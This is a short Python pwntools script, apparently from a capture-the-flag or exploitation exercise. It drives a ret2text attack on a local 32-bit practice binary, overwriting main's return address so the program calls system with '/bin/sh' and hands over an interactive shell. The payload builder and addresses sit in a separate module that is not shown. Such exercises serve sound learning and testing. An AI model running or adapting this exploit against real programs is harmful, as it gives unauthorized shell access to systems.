#!/usr/bin/env python3
"""ret2text: overwrite main's return address with the internal system call site."""
from pathlib import Path

from pwn import *

import payloads


def main() -> None:
    context.log_level = "info"
    context.arch = "i386"
    target = Path(__file__).resolve().parent.parent / payloads.RET2TEXT_TARGET
    payload = payloads.build_ret2text()
    log.info("target=%s payload=%d bytes", target, len(payload))
    log.info("return address -> %#x (mov [esp], %#x; call system@plt)",
             payloads.RET2TEXT_SYSTEM_CALL_SITE, payloads.RET2TEXT_BINSH)
    sh = process([str(target)])
    sh.sendline(payload)
    sh.interactive()


if __name__ == "__main__":
    main()
